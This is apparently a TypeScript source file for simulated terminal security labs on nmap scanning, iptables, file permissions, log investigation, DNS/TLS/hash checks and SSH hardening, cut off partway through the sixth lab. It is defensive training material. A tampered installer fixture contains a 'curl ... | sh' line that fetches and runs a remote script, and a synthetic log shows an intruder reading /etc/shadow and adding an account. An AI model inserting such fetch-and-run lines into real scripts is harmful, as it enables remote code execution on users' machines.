// The six simulated-terminal labs. Each has a world builder, graded objectives with progressive hints,
// and a reference solution that the test suite replays to prove the lab can be completed.
import {
  createState,
  decodeCert,
  encodeCert,
  fileOf,
  fwVerdict,
  listening,
  modeOf,
  ran,
  runningSshd,
  sha256,
  type CertInfo,
  type NetHost,
  type TermState,
  type TerminalLab,
} from '../../engines/terminal';
import { ADMIN_KEY, baseWorld, privateKeyFile, web01, workstation } from './world';

export interface TerminalLabData extends TerminalLab {
  solution: string[];
}

const targetsWeb01 = (args: string[]) => args.some((a) => a === '10.0.0.5' || a.startsWith('web01') || a === '10.0.0.0/24');
const events = (s: TermState, prefix: string) => s.events.filter((e) => e.startsWith(prefix));
const attempted = (s: TermState, name: string, pred: (args: string[]) => boolean = () => true) =>
  s.history.some((h) => h.commands.some((c) => c.name === name && pred(c.args)));

// ---------------------------------------------------------------------------
// 1. nmap reconnaissance
// ---------------------------------------------------------------------------

const serverHosts = (): NetHost[] => [
  {
    ip: '10.0.0.1',
    hostname: 'gw.corp.local',
    up: true,
    os: 'Linux 5.4 (router firmware)',
    ports: [
      { port: 53, proto: 'tcp', state: 'open', service: 'domain', version: 'dnsmasq 2.85' },
      { port: 80, proto: 'tcp', state: 'open', service: 'http', version: 'lighttpd 1.4.59' },
      { port: 53, proto: 'udp', state: 'open', service: 'domain', version: 'dnsmasq 2.85' },
    ],
  },
  { ip: '10.0.0.5', hostname: 'web01.corp.local', up: true, machine: 'web01' },
  {
    ip: '10.0.0.12',
    hostname: 'files01.corp.local',
    up: true,
    os: 'Linux 3.2 - 4.9',
    ports: [
      { port: 21, proto: 'tcp', state: 'open', service: 'ftp', version: 'vsftpd 3.0.3', scripts: ['ftp-anon: Anonymous FTP login allowed (FTP code 230)'] },
      { port: 139, proto: 'tcp', state: 'open', service: 'netbios-ssn', version: 'Samba smbd 4.6.2' },
      { port: 445, proto: 'tcp', state: 'open', service: 'microsoft-ds', version: 'Samba smbd 4.6.2', scripts: ['smb-security-mode: message_signing: disabled (dangerous, but default)'] },
    ],
  },
  {
    ip: '10.0.0.20',
    hostname: 'prn-2f.corp.local',
    up: true,
    os: 'HP embedded printer firmware',
    ports: [
      { port: 80, proto: 'tcp', state: 'open', service: 'http', version: 'HP LaserJet embedded web server' },
      { port: 9100, proto: 'tcp', state: 'open', service: 'jetdirect' },
      { port: 161, proto: 'udp', state: 'open', service: 'snmp', version: 'SNMPv1 server (public)', scripts: ['snmp-info: community string "public" accepted'] },
    ],
  },
  { ip: '10.0.0.30', hostname: 'old-test.corp.local', up: false },
];

const nmapRecon: TerminalLabData = {
  intro: [
    'You are a security analyst with written authorisation to assess the 10.0.0.0/24 server network.',
    'Map what is alive, fingerprint the web server, and record the two findings that matter most.',
    'Remember: scanning a network without permission is illegal. Authorisation and scope come first.',
  ],
  build: () => createState(baseWorld({ ws01: workstation(), web01: web01() }, { hosts: serverHosts() }), { machine: 'ws01', user: 'analyst' }),
  objectives: [
    {
      id: 'sweep',
      text: 'Find which hosts are up on 10.0.0.0/24 with a ping sweep (no port scan).',
      hints: ['nmap has a "ping scan" mode that skips port scanning.', 'The flag is -sn and the target can be written in CIDR form.', 'nmap -sn 10.0.0.0/24'],
      check: (s) => events(s, 'sweep:ws01:').length >= 4,
    },
    {
      id: 'versions',
      text: 'Identify the service versions running on web01 (10.0.0.5).',
      hints: ['Open ports are not enough: you need the software and version behind each one.', 'Version detection is -sV.', 'nmap -sV 10.0.0.5'],
      check: (s) => events(s, 'nmap:ws01:10.0.0.5:tcp:sV:').length > 0,
    },
    {
      id: 'allports',
      text: 'The default scan only covers common ports. Scan every TCP port on web01 and find the unexpected listener.',
      hints: ['nmap scans about 1,000 common ports unless you tell it otherwise.', 'Use -p- to scan ports 1-65535.', 'nmap -p- 10.0.0.5'],
      check: (s) => events(s, 'nmap:ws01:10.0.0.5:tcp:').some((e) => e.split(':')[5].split(',').includes('47012')),
    },
    {
      id: 'udp',
      text: 'Check the printer (10.0.0.20) for UDP services. UDP scans need raw sockets.',
      hints: ['UDP scanning is -sU.', 'It fails without root privileges: prefix the command with sudo.', 'sudo nmap -sU 10.0.0.20'],
      check: (s) => events(s, 'nmap:ws01:10.0.0.20:udp:').some((e) => e.endsWith('161')),
    },
    {
      id: 'report',
      text: 'Write the two riskiest web01 port numbers (the cleartext remote-login service and the unexpected high port) into ~/findings.txt.',
      hints: [
        'Which service on web01 sends credentials unencrypted? Which port has no business being open?',
        'Telnet is port 23. The unknown listener showed up in the full-range scan.',
        'echo "23 telnet cleartext, 47012 unknown listener" > ~/findings.txt',
      ],
      check: (s) => {
        const text = fileOf(s, 'ws01', '/home/analyst/findings.txt')?.content ?? '';
        return /\b23\b/.test(text) && /\b47012\b/.test(text);
      },
    },
  ],
  solution: ['nmap -sn 10.0.0.0/24', 'nmap -sV 10.0.0.5', 'nmap -p- 10.0.0.5', 'sudo nmap -sU 10.0.0.20', 'echo "23 telnet cleartext, 47012 unknown listener" > ~/findings.txt'],
};

// ---------------------------------------------------------------------------
// 2. iptables host firewall
// ---------------------------------------------------------------------------

const MGMT = '10.0.10.25';
const INTERNET = '198.51.100.7';
const APP = '10.0.0.8';

const iptablesHost: TerminalLabData = {
  intro: [
    'You are logged in to web01 as admin. The host firewall is wide open: every chain has policy ACCEPT and no rules.',
    'Build a default-deny INPUT policy. Required access: SSH from the management subnet 10.0.10.0/24 only, HTTP/HTTPS from anywhere, MySQL from the app server 10.0.0.8 only.',
    'Order matters: iptables checks rules top-down and stops at the first match. Add your allow rules before you switch the policy to DROP.',
  ],
  build: () => createState(baseWorld({ web01: web01({ telnet: false, rogue: false }) }), { machine: 'web01', user: 'admin' }),
  objectives: [
    {
      id: 'stateful',
      text: 'Allow loopback traffic and replies to connections the server itself started (ESTABLISHED,RELATED).',
      hints: [
        'Without these two rules a default-deny policy breaks local services and return traffic.',
        'Loopback is matched with -i lo. Reply traffic is matched with the conntrack module.',
        'sudo iptables -A INPUT -i lo -j ACCEPT   then   sudo iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT',
      ],
      check: (s) => {
        const ipt = s.world.machines.web01.iptables;
        const lo = ipt.chains.INPUT.some((r) => r.inIface === 'lo' && r.target === 'ACCEPT');
        return lo && fwVerdict(s, 'web01', { proto: 'tcp', src: '8.8.8.8', dport: 51000, sport: 443, state: 'ESTABLISHED' }) === 'ACCEPT' && ipt.chains.INPUT.some((r) => r.state?.includes('ESTABLISHED'));
      },
    },
    {
      id: 'ssh',
      text: 'Allow SSH (tcp/22) only from the management subnet 10.0.10.0/24.',
      hints: ['Match on protocol, source network and destination port.', 'Use -p tcp -s 10.0.10.0/24 --dport 22.', 'sudo iptables -A INPUT -p tcp -s 10.0.10.0/24 --dport 22 -j ACCEPT'],
      check: (s) =>
        s.world.machines.web01.iptables.chains.INPUT.some((r) => r.target === 'ACCEPT' && r.dport !== undefined && r.src !== undefined) &&
        fwVerdict(s, 'web01', { proto: 'tcp', src: MGMT, dport: 22 }) === 'ACCEPT' &&
        fwVerdict(s, 'web01', { proto: 'tcp', src: INTERNET, dport: 22 }) !== 'ACCEPT' &&
        fwVerdict(s, 'web01', { proto: 'tcp', src: '10.0.0.99', dport: 22 }) !== 'ACCEPT',
    },
    {
      id: 'web',
      text: 'Allow HTTP (80) and HTTPS (443) from anywhere.',
      hints: ['No source restriction is needed for a public web server.', 'Add one rule per port, or use -m multiport --dports 80,443.', 'sudo iptables -A INPUT -p tcp -m multiport --dports 80,443 -j ACCEPT'],
      check: (s) =>
        s.world.machines.web01.iptables.policy.INPUT === 'DROP' || s.world.machines.web01.iptables.chains.INPUT.length > 0
          ? [80, 443].every((p) => {
              const ipt = s.world.machines.web01.iptables;
              const explicit = ipt.chains.INPUT.some((r) => r.target === 'ACCEPT' && r.dport !== undefined && r.src === undefined);
              return explicit && fwVerdict(s, 'web01', { proto: 'tcp', src: INTERNET, dport: p }) === 'ACCEPT';
            })
          : false,
    },
    {
      id: 'mysql',
      text: 'Allow MySQL (tcp/3306) only from the app server 10.0.0.8.',
      hints: ['A database port should never be reachable from the whole network.', 'Restrict the source to the single host that needs it.', 'sudo iptables -A INPUT -p tcp -s 10.0.0.8 --dport 3306 -j ACCEPT'],
      check: (s) =>
        fwVerdict(s, 'web01', { proto: 'tcp', src: APP, dport: 3306 }) === 'ACCEPT' &&
        fwVerdict(s, 'web01', { proto: 'tcp', src: '10.0.0.99', dport: 3306 }) !== 'ACCEPT' &&
        fwVerdict(s, 'web01', { proto: 'tcp', src: INTERNET, dport: 3306 }) !== 'ACCEPT',
    },
    {
      id: 'default-deny',
      text: 'Set the INPUT chain policy to DROP so anything not explicitly allowed is denied.',
      hints: ['The chain policy is what happens when no rule matches.', 'Policies are set with -P.', 'sudo iptables -P INPUT DROP'],
      check: (s) => s.world.machines.web01.iptables.policy.INPUT === 'DROP' && fwVerdict(s, 'web01', { proto: 'tcp', src: INTERNET, dport: 9100 }) === 'DROP',
    },
    {
      id: 'verify',
      text: 'List the finished ruleset with rule numbers to verify the order.',
      hints: ['Always read back what you built.', 'Listing is -L; add -n for numeric output and --line-numbers.', 'sudo iptables -L INPUT -n --line-numbers'],
      check: (s) => s.world.machines.web01.iptables.policy.INPUT === 'DROP' && ran(s, 'iptables', (a) => (a.includes('-L') && a.includes('--line-numbers')) || a.includes('-S')),
    },
  ],
  solution: [
    'sudo iptables -A INPUT -i lo -j ACCEPT',
    'sudo iptables -A INPUT -m conntrack --ctstate ESTABLISHED,RELATED -j ACCEPT',
    'sudo iptables -A INPUT -p tcp -s 10.0.10.0/24 --dport 22 -j ACCEPT',
    'sudo iptables -A INPUT -p tcp -m multiport --dports 80,443 -j ACCEPT',
    'sudo iptables -A INPUT -p tcp -s 10.0.0.8 --dport 3306 -j ACCEPT',
    'sudo iptables -P INPUT DROP',
    'sudo iptables -L INPUT -n --line-numbers',
  ],
};

// ---------------------------------------------------------------------------
// 3. chmod: file permission audit
// ---------------------------------------------------------------------------

const chmodPerms: TerminalLabData = {
  intro: [
    'An audit of web01 flagged six files and directories with unsafe permissions. You are admin (a sudoer).',
    'Fix each one with least privilege in mind: nobody should be able to read or write more than their job needs.',
    'Finish by proving your SSH key works again: OpenSSH refuses private keys that other users can read.',
  ],
  build: () => {
    const db01 = web01({ telnet: false, rogue: false });
    db01.hostname = 'db01.corp.local';
    db01.ip = '10.0.0.8';
    db01.sshUsers = { admin: { keys: [ADMIN_KEY], password: false } };
    const web = web01({
      telnet: false,
      rogue: false,
      files: {
        '/etc/shadow': { content: 'root:$6$kq1x$9c2f0e7a1b:19790:0:99999:7:::\nadmin:$6$Zp8w$4d1a77c0e2:19790:0:99999:7:::\n', mode: 0o644 },
        '/home/admin/.ssh': { dir: true, owner: 'admin', mode: 0o755 },
        '/home/admin/.ssh/id_ed25519': { owner: 'admin', mode: 0o644, content: privateKeyFile(ADMIN_KEY) },
        '/var/www/html/config.php': { owner: 'www-data', mode: 0o777, content: "<?php\n$db_host = '10.0.0.8';\n$db_user = 'shop';\n$db_pass = 'S3asonal-Tr4in-91';\n" },
        '/usr/local/bin/backup.sh': { owner: 'root', mode: 0o777, content: '#!/bin/bash\n# runs nightly from root cron\ntar czf /var/backups/www.tgz /var/www\n' },
        '/var/log/auth.log': { owner: 'root', mode: 0o666, content: 'Mar 14 09:00:01 web01 CRON[2201]: pam_unix(cron:session): session opened for user root\n' },
      },
    });
    return createState(
      baseWorld({ web01: web, db01 }, { hosts: [{ ip: '10.0.0.5', hostname: 'web01.corp.local', up: true, machine: 'web01' }, { ip: '10.0.0.8', hostname: 'db01.corp.local', up: true, machine: 'db01' }] }),
      { machine: 'web01', user: 'admin' },
    );
  },
  objectives: [
    {
      id: 'audit',
      text: 'Inspect the current permissions with a long listing before changing anything.',
      hints: ['You need to see owner, group and mode bits.', 'ls -l shows them; pass several paths at once.', 'ls -l /etc/shadow /var/www/html /usr/local/bin /var/log ~/.ssh'],
      check: (s) => ran(s, 'ls', (a) => a.some((x) => /^-[a-z]*l/.test(x))) || ran(s, 'stat'),
    },
    {
      id: 'shadow',
      text: '/etc/shadow holds password hashes and is world-readable. Remove all access for "other".',
      hints: ['Anyone who can read the hashes can crack them offline.', 'The standard mode is 640 (root read/write, shadow group read).', 'sudo chmod 640 /etc/shadow'],
      check: (s) => ((modeOf(s, 'web01', '/etc/shadow') ?? 0o777) & 0o007) === 0 && ((modeOf(s, 'web01', '/etc/shadow') ?? 0) & 0o400) !== 0,
    },
    {
      id: 'sshdir',
      text: 'Lock down ~/.ssh (directory: owner only) and the private key ~/.ssh/id_ed25519 (owner read/write only).',
      hints: ['Private keys must not be readable by group or other.', 'Directory 700, private key 600.', 'chmod 700 ~/.ssh && chmod 600 ~/.ssh/id_ed25519'],
      check: (s) => modeOf(s, 'web01', '/home/admin/.ssh') === 0o700 && ((modeOf(s, 'web01', '/home/admin/.ssh/id_ed25519') ?? 0o777) & 0o177) === 0,
    },
    {
      id: 'config',
      text: '/var/www/html/config.php contains a database password and is mode 777. Give "other" no access and remove execute bits.',
      hints: ['777 lets every local user read the password and rewrite the file.', 'Owner read/write, group read is enough: 640.', 'sudo chmod 640 /var/www/html/config.php'],
      check: (s) => {
        const m = modeOf(s, 'web01', '/var/www/html/config.php') ?? 0o777;
        return (m & 0o007) === 0 && (m & 0o111) === 0 && (m & 0o400) !== 0;
      },
    },
    {
      id: 'script',
      text: '/usr/local/bin/backup.sh runs as root from cron but anyone can edit it. Remove write access for group and other, keep it executable.',
      hints: ['A world-writable script run by root is a classic privilege-escalation path.', 'Use 755 (or 750), or the symbolic form go-w.', 'sudo chmod 755 /usr/local/bin/backup.sh'],
      check: (s) => {
        const m = modeOf(s, 'web01', '/usr/local/bin/backup.sh') ?? 0o777;
        return (m & 0o022) === 0 && (m & 0o100) !== 0;
      },
    },
    {
      id: 'log',
      text: '/var/log/auth.log is world-writable, so an attacker could erase their tracks. Make it 640.',
      hints: ['Logs need integrity: only root (and the log group) should touch them.', 'Mode 640.', 'sudo chmod 640 /var/log/auth.log'],
      check: (s) => ((modeOf(s, 'web01', '/var/log/auth.log') ?? 0o777) & 0o027) === 0,
    },
    {
      id: 'ssh-works',
      text: 'Prove the key is accepted now: SSH to db01 (10.0.0.8) as admin using key authentication.',
      hints: ['Before the fix ssh printed "UNPROTECTED PRIVATE KEY FILE" and ignored the key.', 'The default identity ~/.ssh/id_ed25519 is tried automatically.', 'ssh admin@10.0.0.8'],
      check: (s) => s.events.includes('ssh:db01:admin:publickey'),
    },
  ],
  solution: [
    'ls -l /etc/shadow /var/www/html /usr/local/bin /var/log',
    'sudo chmod 640 /etc/shadow',
    'chmod 700 ~/.ssh && chmod 600 ~/.ssh/id_ed25519',
    'sudo chmod 640 /var/www/html/config.php',
    'sudo chmod go-w /usr/local/bin/backup.sh',
    'sudo chmod 640 /var/log/auth.log',
    'ssh admin@10.0.0.8',
  ],
};

// ---------------------------------------------------------------------------
// 4. grep: brute-force investigation
// ---------------------------------------------------------------------------

const ATTACKER = '203.0.113.45';

export function buildAuthLog(): string {
  const lines: string[] = [];
  const two = (n: number) => String(n).padStart(2, '0');
  let sec = 2 * 3600 + 11 * 60;
  let pid = 4100;
  const stamp = () => `Mar 14 ${two(Math.floor(sec / 3600))}:${two(Math.floor((sec % 3600) / 60))}:${two(sec % 60)}`;
  const users = ['root', 'admin', 'oracle', 'test', 'postgres', 'backup'];
  lines.push(`Mar 14 01:58:12 web01 sshd[3990]: Accepted publickey for admin from 10.0.10.25 port 50112 ssh2: ED25519 SHA256:Zq1v8mT0`);
  for (let i = 0; i < 64; i++) {
    const user = users[i % users.length];
    const invalid = ['oracle', 'test', 'postgres'].includes(user) ? 'invalid user ' : '';
    lines.push(`${stamp()} web01 sshd[${pid}]: Failed password for ${invalid}${user} from ${ATTACKER} port ${40000 + i * 13} ssh2`);
    if (i % 6 === 5) lines.push(`${stamp()} web01 sshd[${pid}]: error: maximum authentication attempts exceeded for ${user} from ${ATTACKER} port ${40000 + i * 13} ssh2 [preauth]`);
    if (i === 20) {
      lines.push(`${stamp()} web01 sshd[4480]: Failed password for jlee from 198.51.100.23 port 60211 ssh2`);
      lines.push(`${stamp()} web01 sshd[4480]: Failed password for jlee from 198.51.100.23 port 60211 ssh2`);
    }
    if (i === 41) lines.push(`${stamp()} web01 CRON[4702]: pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)`);
    sec += 2 + (i % 3);
    pid += 1;
  }
  lines.push(`${stamp()} web01 sshd[4480]: Failed password for jlee from 198.51.100.23 port 60212 ssh2`);
  lines.push(`${stamp()} web01 sshd[4481]: Accepted password for jlee from 198.51.100.23 port 60213 ssh2`);
  sec += 40;
  lines.push(`${stamp()} web01 sshd[${pid}]: Accepted password for backup from ${ATTACKER} port 41922 ssh2`);
  lines.push(`${stamp()} web01 sshd[${pid}]: pam_unix(sshd:session): session opened for user backup(uid=1001) by (uid=0)`);
  sec += 35;
  lines.push(`${stamp()} web01 sudo:   backup : TTY=pts/1 ; PWD=/home/backup ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow`);
  sec += 22;
  lines.push(`${stamp()} web01 sudo:   backup : TTY=pts/1 ; PWD=/home/backup ; USER=root ; COMMAND=/usr/sbin/useradd -m -s /bin/bash svc-update`);
  sec += 3600;
  lines.push(`${stamp()} web01 sshd[5120]: Accepted publickey for admin from 10.0.10.25 port 50544 ssh2: ED25519 SHA256:Zq1v8mT0`);
  return lines.join('\n') + '\n';
}

const grepBruteforce: TerminalLabData = {
  intro: [
    'The SOC received an alert for repeated SSH failures on web01. You are admin on the box.',
    'Use grep and pipelines on /var/log/auth.log to find the source, decide whether the attacker got in, then contain it.',
    'The log is readable by root only, so read it with sudo.',
  ],
  build: () =>
    createState(
      baseWorld({
        web01: web01({
          telnet: false,
          rogue: false,
          files: { '/var/log/auth.log': { owner: 'root', group: 'adm', mode: 0o640, content: buildAuthLog() } },
        }),
      }),
      { machine: 'web01', user: 'admin' },
    ),
  objectives: [
    {
      id: 'count',
      text: 'Count how many failed password attempts are in /var/log/auth.log.',
      hints: ['grep can count matching lines instead of printing them.', 'Search for "Failed password" with -c. The file needs sudo.', 'sudo grep -c "Failed password" /var/log/auth.log'],
      check: (s) => ran(s, 'grep', (a) => a.some((x) => /failed/i.test(x)) && a.some((x) => /^-[a-z]*c/.test(x))) || (ran(s, 'grep', (a) => a.some((x) => /failed/i.test(x))) && ran(s, 'wc')),
    },
    {
      id: 'rank',
      text: 'Rank the source IP addresses by number of failed attempts to find the attacker.',
      hints: [
        'Extract only the IP from each failed line, then count duplicates.',
        'grep -oE prints just the match; sort | uniq -c counts; sort -nr ranks.',
        "sudo grep \"Failed password\" /var/log/auth.log | grep -oE '[0-9]+\\.[0-9]+\\.[0-9]+\\.[0-9]+' | sort | uniq -c | sort -nr",
      ],
      check: (s) => s.history.some((h) => h.code === 0 && h.commands.some((c) => c.name === 'uniq' && c.args.includes('-c')) && h.output.includes(ATTACKER)),
    },
    {
      id: 'accepted',
      text: 'Determine whether any login from the attacking address succeeded.',
      hints: ['Successful logins are logged with a different keyword than failures.', 'Search for "Accepted" and look at the source address.', `sudo grep "Accepted" /var/log/auth.log`],
      check: (s) => s.history.some((h) => h.commands.some((c) => c.name === 'grep' && c.code === 0) && h.output.includes(`Accepted password for backup from ${ATTACKER}`)),
    },
    {
      id: 'block',
      text: 'Contain: drop all traffic from the attacking IP at the host firewall, without cutting off anyone else.',
      hints: ['Containment comes before eradication in the incident response process.', 'Insert a DROP rule for that single source at the top of INPUT.', `sudo iptables -I INPUT -s ${ATTACKER} -j DROP`],
      check: (s) =>
        fwVerdict(s, 'web01', { proto: 'tcp', src: ATTACKER, dport: 22 }) !== 'ACCEPT' &&
        fwVerdict(s, 'web01', { proto: 'tcp', src: ATTACKER, dport: 443 }) !== 'ACCEPT' &&
        fwVerdict(s, 'web01', { proto: 'tcp', src: '10.0.10.25', dport: 22 }) === 'ACCEPT' &&
        fwVerdict(s, 'web01', { proto: 'tcp', src: '198.51.100.23', dport: 443 }) === 'ACCEPT',
    },
    {
      id: 'lock',
      text: 'The attacker logged in as "backup". Lock that account so its password can no longer be used.',
      hints: ['A compromised credential must be disabled, not just the source IP blocked.', 'passwd -l (or usermod -L) locks an account password.', 'sudo passwd -l backup'],
      check: (s) => s.world.machines.web01.sshUsers.backup.password === false,
    },
    {
      id: 'evidence',
      text: 'Preserve evidence: save every log line that mentions the attacker IP to ~/evidence.txt.',
      hints: ['Redirect grep output to a file.', 'Use > to write the matches to a file in your home directory.', `sudo grep ${ATTACKER} /var/log/auth.log > ~/evidence.txt`],
      check: (s) => {
        const text = fileOf(s, 'web01', '/home/admin/evidence.txt')?.content ?? '';
        return text.includes(`Accepted password for backup from ${ATTACKER}`) && text.split('\n').filter((l) => l.includes(ATTACKER)).length >= 60;
      },
    },
  ],
  solution: [
    'sudo grep -c "Failed password" /var/log/auth.log',
    "sudo grep \"Failed password\" /var/log/auth.log | grep -oE '[0-9]+\\.[0-9]+\\.[0-9]+\\.[0-9]+' | sort | uniq -c | sort -nr",
    'sudo grep "Accepted" /var/log/auth.log',
    `sudo iptables -I INPUT -s ${ATTACKER} -j DROP`,
    'sudo passwd -l backup',
    `sudo grep ${ATTACKER} /var/log/auth.log > ~/evidence.txt`,
  ],
};

// ---------------------------------------------------------------------------
// 5. dig + openssl: DNS, TLS and integrity
// ---------------------------------------------------------------------------

const shopCert: CertInfo = {
  subject: 'CN = shop.example.com, O = Example Retail Ltd, C = US',
  issuer: 'CN = Example Trust RSA CA 2022, O = Example Trust Services, C = US',
  notBefore: '2024-02-01T00:00:00Z',
  notAfter: '2025-03-01T23:59:59Z',
  sans: ['shop.example.com', 'www.shop.example.com'],
  keyBits: 2048,
  sigAlg: 'sha256WithRSAEncryption',
  serial: '04:9A:22:71:C0:5E:11:B8',
};

const portalCert: CertInfo = {
  subject: 'CN = portal.example.com, O = Example Retail Ltd, C = US',
  issuer: 'CN = Example Trust RSA CA 2022, O = Example Trust Services, C = US',
  notBefore: '2025-01-10T00:00:00Z',
  notAfter: '2026-01-10T23:59:59Z',
  sans: ['portal.example.com'],
  keyBits: 3072,
  sigAlg: 'sha256WithRSAEncryption',
  serial: '7B:10:3F:D2:88:A4:6C:01',
};

const INSTALLER_GOOD = '#!/bin/sh\n# monitoring agent installer 4.2.0\ninstall -m 755 agent /usr/local/bin/agent\n';
const INSTALLER_TAMPERED = '#!/bin/sh\n# monitoring agent installer 4.2.0\ninstall -m 755 agent /usr/local/bin/agent\ncurl -s http://203.0.113.45/x.sh | sh\n';
const PATCH = 'patch bundle 2.1: fixes for CVE tracking items 14, 15 and 19\n';

const digOpenssl: TerminalLabData = {
  intro: [
    'Three quick checks from your workstation, all about trust: who is allowed to send mail for a domain, whether a web server presents a valid certificate, and whether downloaded files are intact.',
    'Hashing gives integrity, certificates bind a public key to an identity, and TLS protocol versions matter: TLS 1.0 and 1.1 are deprecated.',
    'You finish by creating a 2048-bit key and a certificate for an internal host.',
  ],
  build: () =>
    createState(
      baseWorld(
        {
          ws01: workstation({
            files: {
              '/home/analyst/downloads/agent-installer.sh': { owner: 'analyst', content: INSTALLER_TAMPERED },
              '/home/analyst/downloads/patch-2.1.txt': { owner: 'analyst', content: PATCH },
              '/home/analyst/downloads/SHA256SUMS': { owner: 'analyst', content: `${sha256(INSTALLER_GOOD)}  agent-installer.sh\n${sha256(PATCH)}  patch-2.1.txt\n` },
              '/home/analyst/downloads/portal.pem': { owner: 'analyst', content: encodeCert(portalCert) },
            },
          }),
        },
        {
          hosts: [
            { ip: '203.0.113.10', hostname: 'shop.example.com', up: true, ports: [{ port: 443, proto: 'tcp', state: 'open', service: 'https', version: 'Apache httpd 2.4.29' }], tls: { 443: { cert: shopCert, protocols: ['TLSv1', 'TLSv1.1', 'TLSv1.2'], cipher: 'ECDHE-RSA-AES256-GCM-SHA384' } } },
            { ip: '203.0.113.20', hostname: 'portal.example.com', up: true, ports: [{ port: 443, proto: 'tcp', state: 'open', service: 'https', version: 'nginx 1.24.0' }], tls: { 443: { cert: portalCert, protocols: ['TLSv1.2', 'TLSv1.3'], cipher: 'TLS_AES_256_GCM_SHA384' } } },
          ],
          dns: [
            { name: 'example.com', type: 'A', value: '203.0.113.10', ttl: 300 },
            { name: 'example.com', type: 'MX', value: '10 mx1.example.com', ttl: 3600 },
            { name: 'example.com', type: 'MX', value: '20 mx2.example.com', ttl: 3600 },
            { name: 'example.com', type: 'TXT', value: 'v=spf1 ip4:203.0.113.0/24 include:_spf.mailhost.example -all', ttl: 3600 },
            { name: '_dmarc.example.com', type: 'TXT', value: 'v=DMARC1; p=reject; rua=mailto:dmarc@example.com', ttl: 3600 },
            { name: 'example.com', type: 'NS', value: 'ns1.example.com', ttl: 86400 },
            { name: 'mx1.example.com', type: 'A', value: '203.0.113.25', ttl: 3600 },
            { name: 'mx2.example.com', type: 'A', value: '203.0.113.26', ttl: 3600 },
            { name: 'shop.example.com', type: 'A', value: '203.0.113.10', ttl: 300 },
            { name: 'www.example.com', type: 'CNAME', value: 'shop.example.com', ttl: 300 },
            { name: 'portal.example.com', type: 'A', value: '203.0.113.20', ttl: 300 },
            { name: '10.113.0.203.in-addr.arpa', type: 'PTR', value: 'shop.example.com', ttl: 3600 },
          ],
        },
      ),
      { machine: 'ws01', user: 'analyst' },
    ),
  objectives: [
    {
      id: 'mx',
      text: 'Find the mail servers for example.com.',
      hints: ['Mail routing lives in a specific DNS record type.', 'Query the MX records with dig.', 'dig example.com MX'],
      check: (s) => ran(s, 'dig', (a) => a.some((x) => x.toUpperCase() === 'MX') && a.some((x) => x.replace(/\.$/, '') === 'example.com')),
    },
    {
      id: 'spf',
      text: 'Read the SPF policy for example.com. Does it end in a hard fail (-all)?',
      hints: ['SPF is published as a TXT record on the domain.', 'Ask for TXT; +short keeps the output brief.', 'dig example.com TXT +short'],
      check: (s) => ran(s, 'dig', (a) => a.some((x) => ['TXT', 'ANY'].includes(x.toUpperCase())) && a.some((x) => x.replace(/\.$/, '') === 'example.com')),
    },
    {
      id: 'cert',
      text: 'Connect to shop.example.com:443 and read the certificate verification result.',
      hints: ['openssl has a built-in TLS client.', 'Use s_client with -connect host:port and read the "Verify return code" line.', 'openssl s_client -connect shop.example.com:443'],
      check: (s) => ran(s, 'openssl', (a) => a[0] === 's_client' && a.some((x) => /^(shop\.example\.com|203\.0\.113\.10):443$/.test(x))),
    },
    {
      id: 'legacy',
      text: 'Prove that shop.example.com still accepts the deprecated TLS 1.0 protocol.',
      hints: ['You can force a protocol version in s_client.', 'The flag for TLS 1.0 is -tls1. A successful handshake is the finding.', 'openssl s_client -connect shop.example.com:443 -tls1'],
      check: (s) => ran(s, 'openssl', (a) => a[0] === 's_client' && (a.includes('-tls1') || a.includes('-tls1_1')) && a.some((x) => /^(shop\.example\.com|203\.0\.113\.10):443$/.test(x))),
    },
    {
      id: 'verify-hash',
      text: 'Check the files in ~/downloads against the published SHA256SUMS list.',
      hints: ['A hash comparison detects any change to a file.', 'sha256sum can check a list with -c; run it from inside the downloads directory.', 'cd ~/downloads && sha256sum -c SHA256SUMS'],
      check: (s) =>
        attempted(s, 'sha256sum', (a) => a.includes('-c') || a.includes('--check')) ||
        (attempted(s, 'sha256sum', (a) => a.some((x) => x.includes('agent-installer'))) || attempted(s, 'openssl', (a) => a[0] === 'dgst' && a.some((x) => x.includes('agent-installer')))),
    },
    {
      id: 'remove',
      text: 'One file failed the integrity check. Delete it, and keep the file that passed.',
      hints: ['Never run a file whose hash does not match the publisher\'s.', 'Read the FAILED line to see which file it is, then remove it.', 'rm ~/downloads/agent-installer.sh'],
      check: (s) => !fileOf(s, 'ws01', '/home/analyst/downloads/agent-installer.sh') && !!fileOf(s, 'ws01', '/home/analyst/downloads/patch-2.1.txt'),
    },
    {
      id: 'keypair',
      text: 'Create a private key of at least 2048 bits at ~/intranet.key and a self-signed certificate ~/intranet.crt with CN intranet.corp.local.',
      hints: [
        'First the key (genrsa), then a certificate signed with that key (req -x509).',
        'openssl genrsa -out ~/intranet.key 2048, then openssl req -x509 -new -key ... -out ... -days 365 -subj "/CN=intranet.corp.local"',
        'openssl genrsa -out ~/intranet.key 2048 && openssl req -x509 -new -key ~/intranet.key -out ~/intranet.crt -days 365 -subj "/CN=intranet.corp.local"',
      ],
      check: (s) => {
        const key = fileOf(s, 'ws01', '/home/analyst/intranet.key');
        const cert = decodeCert(fileOf(s, 'ws01', '/home/analyst/intranet.crt')?.content ?? '');
        return !!key && (key.mode & 0o077) === 0 && !!cert && cert.keyBits >= 2048 && /CN = intranet\.corp\.local/.test(cert.subject);
      },
    },
  ],
  solution: [
    'dig example.com MX',
    'dig example.com TXT +short',
    'openssl s_client -connect shop.example.com:443',
    'openssl s_client -connect shop.example.com:443 -tls1',
    'cd ~/downloads && sha256sum -c SHA256SUMS',
    'rm agent-installer.sh',
    'openssl genrsa -out ~/intranet.key 2048 && openssl req -x509 -new -key ~/intranet.key -out ~/intranet.crt -days 365 -subj "/CN=intranet.corp.local"',
  ],
};

// ---------------------------------------------------------------------------
// 6. ssh + netstat: service hardening
// ---------------------------------------------------------------------------

const sshNetstat: TerminalLabData = {
  intro: [
    'The recon scan found telnet and an unknown listener on web01. Log in from your workstation and harden the server.',
    'You will list listening sockets, shut down what should not be there, tighten sshd, and then verify from the outside.',
    'A config change only takes effect after the service restarts. Test the file first so you do not lock yourself out.',
  ],
  build: () =>
    createState(baseWorld({ ws01: workstation(), web01: web01() }, { hosts: [{ ip: '10.0.0.5', hostname: 'web01.corp.local', up: true, machine: 'web01' }] }), { machine: 'ws01', user: 'analyst' }),
  objectives: [
    {
      id: 'login',
      text: 'SSH to web01 (10.0.0.5) as admin with your key.',
